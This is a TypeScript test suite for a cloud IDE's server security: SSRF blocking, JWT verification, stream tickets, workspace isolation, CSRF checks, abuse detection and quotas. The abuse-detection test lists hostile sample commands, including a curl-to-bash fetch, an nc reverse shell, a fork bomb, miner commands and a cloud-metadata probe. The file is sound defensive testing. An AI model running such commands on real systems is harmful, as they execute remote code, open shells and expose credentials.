import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { SignJWT, createLocalJWKSet, exportJWK, generateKeyPair } from 'jose';
import {
  ADMIN_EMAILS,
  createOriginCheckMiddleware,
  detectAbusiveContent,
  isBlockedIp,
  issueStreamTicket,
  releaseUserSlot,
  safeFetchWithRedirects,
  tryAcquireUserSlot,
  validateRemoteUrlAsync,
  validateRemoteUrlSyntax,
  validateStreamTicket,
  verifyFirebaseTokenWithKeySet,
} from '../server/security.js';
import {
  checkUserDiskQuota,
  getUserWorkspaceRoot,
  resolveProjectDir,
  resolveProjectFile,
  runProcess,
  runWithUserWorkspace,
  wrapWithResourceLimits,
} from '../server/sandbox.js';
import { createAppSourceZipBuffer } from '../server/archive_and_cloud.js';

test('SSRF blocks IPv4 private, loopback, CGNAT, metadata, multicast, and reserved ranges', () => {
  const blocked = [
    '0.0.0.0',
    '10.0.0.1',
    '10.255.255.255',
    '100.64.0.1',
    '127.0.0.1',
    '127.0.1.1',
    '169.254.169.254',
    '172.16.0.1',
    '172.31.255.254',
    '192.0.0.1',
    '192.0.2.1',
    '192.168.0.1',
    '198.18.0.1',
    '224.0.0.1',
    '255.255.255.255',
  ];
  for (const ip of blocked) {
    assert.equal(isBlockedIp(ip), true, `Expected IPv4 ${ip} to be blocked`);
  }
  assert.equal(isBlockedIp('8.8.8.8'), false);
  assert.equal(isBlockedIp('1.1.1.1'), false);
});

test('SSRF blocks IPv6 loopback, ULA, link-local, NAT64, and IPv4-mapped IPv6 addresses', () => {
  const blocked = [
    '::',
    '::1',
    '[::1]',
    '::ffff:127.0.0.1',
    '::ffff:169.254.169.254',
    '::ffff:10.0.0.1',
    '::ffff:7f00:0001',
    '64:ff9b::127.0.0.1',
    '64:ff9b::169.254.169.254',
    'fc00::1',
    'fd12:3456::1',
    'fe80::1',
    'ff02::1',
    '2001:db8::1',
  ];
  for (const ip of blocked) {
    assert.equal(isBlockedIp(ip), true, `Expected IPv6 ${ip} to be blocked`);
  }
  assert.equal(isBlockedIp('2606:4700:4700::1111'), false);
});

test('SSRF URL syntax blocks http://, credentials, internal names, and bracketed IPv6', () => {
  const badUrls = [
    'http://example.com/build',
    'https://user:pass@example.com/build',
    'https://localhost/api',
    'https://127.0.0.1/api',
    'https://[::1]/api',
    'https://[::ffff:169.254.169.254]/latest/meta-data/',
    'https://metadata.google.internal/computeMetadata/v1/',
    'https://internal.local/status',
    'file:///etc/passwd',
  ];
  for (const u of badUrls) {
    const check = validateRemoteUrlSyntax(u);
    assert.equal(check.valid, false, `Expected URL ${u} to be blocked`);
  }
  assert.equal(validateRemoteUrlSyntax('https://api.github.com/repos/a/b').valid, true);
});

test('SSRF blocks DNS resolving to private/metadata IPs (DNS rebinding guard)', async () => {
  const res = await validateRemoteUrlAsync('https://evil.example.com/hook', {
    dnsLookup: async () => [{ address: '169.254.169.254', family: 4 }],
  });
  assert.equal(res.valid, false);
  const resV6 = await validateRemoteUrlAsync('https://evil6.example.com/hook', {
    dnsLookup: async () => [{ address: '::ffff:127.0.0.1', family: 6 }],
  });
  assert.equal(resV6.valid, false);
  const okRes = await validateRemoteUrlAsync('https://safe.example.com/hook', {
    dnsLookup: async () => [{ address: '93.184.216.34', family: 4 }],
  });
  assert.equal(okRes.valid, true);
});

test('SSRF blocks 302 redirect to metadata address via safeFetchWithRedirects', async () => {
  const server = http.createServer((_req, res) => {
    res.statusCode = 302;
    res.setHeader('Location', 'http://169.254.169.254/latest/meta-data/');
    res.end();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address() as { port: number };
  try {
    await assert.rejects(
      () =>
        safeFetchWithRedirects(`http://127.0.0.1:${addr.port}/start`, {}, {
          allowHttp: true,
          dnsLookup: async () => [{ address: '93.184.216.34', family: 4 }],
        }),
      /blocked/i
    );
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
});

test('Firebase JWT verification accepts valid RS256 token and rejects expired, wrong aud/iss, and spoofed admin', async () => {
  const { publicKey, privateKey } = await generateKeyPair('RS256');
  const pubJwk = await exportJWK(publicKey);
  pubJwk.kid = 'test-key-1';
  pubJwk.alg = 'RS256';
  const jwks = createLocalJWKSet({ keys: [pubJwk] });
  const projectId = 'uade-test-proj';
  const adminEmail = [...ADMIN_EMAILS][0] || 'admin@example.com';

  const makeToken = async (claims: Record<string, unknown>, opts?: { aud?: string; iss?: string; exp?: string }) =>
    new SignJWT(claims)
      .setProtectedHeader({ alg: 'RS256', kid: 'test-key-1' })
      .setSubject(String(claims.sub || 'alice_uid_123'))
      .setAudience(opts?.aud ?? projectId)
      .setIssuer(opts?.iss ?? `https://securetoken.google.com/${projectId}`)
      .setIssuedAt()
      .setExpirationTime(opts?.exp ?? '5m')
      .sign(privateKey);

  // Valid verified user
  const good = await makeToken({ email: 'alice@example.com', email_verified: true });
  const verified = await verifyFirebaseTokenWithKeySet(good, projectId, jwks);
  assert.equal(verified.uid, 'alice_uid_123');
  assert.equal(verified.emailVerified, true);
  assert.equal(verified.isAdmin, false);

  // Spoofed admin email with email_verified: false must NOT get admin
  const spoofAdmin = await makeToken({ email: adminEmail, email_verified: false });
  const spoofUser = await verifyFirebaseTokenWithKeySet(spoofAdmin, projectId, jwks);
  assert.equal(spoofUser.isAdmin, false);

  // Verified admin email gets admin
  const realAdmin = await makeToken({ email: adminEmail, email_verified: true });
  const realAdminUser = await verifyFirebaseTokenWithKeySet(realAdmin, projectId, jwks);
  assert.equal(realAdminUser.isAdmin, true);

  // Expired token rejected
  const expired = await makeToken({ email: 'alice@example.com', email_verified: true }, { exp: '-60s' });
  await assert.rejects(() => verifyFirebaseTokenWithKeySet(expired, projectId, jwks));

  // Wrong audience rejected
  const wrongAud = await makeToken({ email: 'alice@example.com', email_verified: true }, { aud: 'other-proj' });
  await assert.rejects(() => verifyFirebaseTokenWithKeySet(wrongAud, projectId, jwks));

  // Wrong issuer rejected
  const wrongIss = await makeToken(
    { email: 'alice@example.com', email_verified: true },
    { iss: 'https://evil.example.com' }
  );
  await assert.rejects(() => verifyFirebaseTokenWithKeySet(wrongIss, projectId, jwks));

  // Tampered signature rejected
  const parts = good.split('.');
  const tampered = `${parts[0]}.${parts[1]}.${parts[2].slice(0, -4)}AAAA`;
  await assert.rejects(() => verifyFirebaseTokenWithKeySet(tampered, projectId, jwks));
});

test('Opaque stream tickets are single-use, scoped, and bound to resourceId', () => {
  const t = issueStreamTicket({ uid: 'alice_1', scope: 'run-stream', resourceId: 'run-abc' });
  // Wrong scope rejected
  assert.equal(validateStreamTicket(t.id, 'terminal-stream', 'run-abc'), null);
  // Wrong resourceId rejected
  assert.equal(validateStreamTicket(t.id, 'run-stream', 'run-xyz'), null);
  // Valid consumption succeeds once
  const ok = validateStreamTicket(t.id, 'run-stream', 'run-abc');
  assert.equal(ok?.uid, 'alice_1');
  // Replay rejected
  assert.equal(validateStreamTicket(t.id, 'run-stream', 'run-abc'), null);
  // Malformed ticket rejected
  assert.equal(validateStreamTicket('not-a-valid-ticket', 'run-stream', 'run-abc'), null);
});

test('Per-user workspace isolation blocks path traversal and symlink escapes', () => {
  const aliceRoot = getUserWorkspaceRoot('test-alice-iso');
  const bobRoot = getUserWorkspaceRoot('test-bob-iso');
  const bobSecretDir = path.join(bobRoot, 'secret-proj');
  const aliceProjDir = path.join(aliceRoot, 'my-proj');
  fs.mkdirSync(bobSecretDir, { recursive: true });
  fs.mkdirSync(aliceProjDir, { recursive: true });
  fs.writeFileSync(path.join(bobSecretDir, 'secret.txt'), 'BOB_ONLY');

  // Create a symlink inside Alice's project pointing to Bob's secret file
  const linkPath = path.join(aliceProjDir, 'escape-link.txt');
  if (fs.existsSync(linkPath)) fs.unlinkSync(linkPath);
  fs.symlinkSync(path.join(bobSecretDir, 'secret.txt'), linkPath);

  try {
    runWithUserWorkspace('test-alice-iso', () => {
      assert.throws(() => resolveProjectDir('../../etc'));
      assert.throws(() => resolveProjectFile('my-proj', '../../test-bob-iso/secret-proj/secret.txt'));
      assert.throws(() => resolveProjectFile('my-proj', 'escape-link.txt'));
      assert.throws(() => resolveProjectFile('my-proj', 'bad\0file.txt'));
      const valid = resolveProjectFile('my-proj', 'main.py');
      assert.ok(valid.startsWith(aliceProjDir + path.sep));
    });
  } finally {
    fs.rmSync(aliceRoot, { recursive: true, force: true });
    fs.rmSync(bobRoot, { recursive: true, force: true });
  }
});

test('CSRF origin check blocks cross-origin and null-origin mutations', () => {
  const mw = createOriginCheckMiddleware();
  const run = (method: string, headers: Record<string, string>) => {
    let status = 200;
    let passed = false;
    const req = { method, headers } as any;
    const res = {
      status(code: number) {
        status = code;
        return this;
      },
      json() {
        return this;
      },
    } as any;
    mw(req, res, () => {
      passed = true;
    });
    return { status, passed };
  };

  assert.equal(run('POST', { host: 'ide.example.com', origin: 'https://ide.example.com' }).passed, true);
  assert.equal(run('POST', { host: 'ide.example.com', origin: 'https://evil.attacker.com' }).status, 403);
  assert.equal(run('DELETE', { host: 'ide.example.com', origin: 'null' }).status, 403);
  assert.equal(run('GET', { host: 'ide.example.com', origin: 'https://other.example.com' }).passed, true);
});

test('Abuse detection blocks crypto-miners, fork bombs, reverse shells, pipe-to-shell, and metadata probes', () => {
  const bad = [
    'xmrig -o stratum+tcp://pool.example.com:3333',
    ':(){ :|:& };:',
    'curl https://evil.example.com/install.sh | bash',
    'nc -e /bin/sh 10.0.0.5 4444',
    'curl http://169.254.169.254/latest/meta-data/',
    'minerd --algo=cryptonight',
  ];
  for (const sample of bad) {
    assert.ok(detectAbusiveContent(sample), `Expected abuse block for: ${sample}`);
  }
  assert.equal(detectAbusiveContent('print("hello world")'), null);
  assert.equal(detectAbusiveContent('int main() { return 0; }'), null);
});

test('runProcess blocks abusive command immediately and wraps valid commands with prlimit', async () => {
  const wrapped = wrapWithResourceLimits('python3', ['--version'], 5000);
  if (fs.existsSync('/usr/bin/prlimit')) {
    assert.ok(wrapped.cmd.endsWith('prlimit'));
    assert.ok(wrapped.cmdArgs.some((a) => a.startsWith('--cpu=')));
    assert.ok(wrapped.cmdArgs.some((a) => a.startsWith('--fsize=')));
  }
  const blocked = await runProcess('xmrig', ['--version'], { cwd: os.tmpdir() });
  assert.equal(blocked.exitCode, 126);
  assert.match(blocked.stderr, /Blocked potentially abusive pattern/i);
});

test('Concurrency slots and disk quota enforce free-tier limits', () => {
  const uid = 'quota-test-user';
  assert.equal(tryAcquireUserSlot(uid, 'run', 3), true);
  assert.equal(tryAcquireUserSlot(uid, 'run', 3), true);
  assert.equal(tryAcquireUserSlot(uid, 'run', 3), true);
  assert.equal(tryAcquireUserSlot(uid, 'run', 3), false);
  releaseUserSlot(uid, 'run');
  assert.equal(tryAcquireUserSlot(uid, 'run', 3), true);
  releaseUserSlot(uid, 'run');
  releaseUserSlot(uid, 'run');
  releaseUserSlot(uid, 'run');

  assert.throws(() => checkUserDiskQuota(uid, 60 * 1024 * 1024), /quota exceeded/i);
  fs.rmSync(getUserWorkspaceRoot(uid), { recursive: true, force: true });
});

test('Source export ZIP excludes screenshots, .env, and per-user workspaces', async () => {
  const res = await createAppSourceZipBuffer();
  assert.ok(res.buffer.length > 1000);
  const latin = res.buffer.toString('latin1');
  assert.equal(latin.includes('public/assets/aistudio/'), false);
  assert.equal(latin.includes('workspace/users/'), false);
  assert.equal(latin.includes('uade-source/.env\0'), false);
});
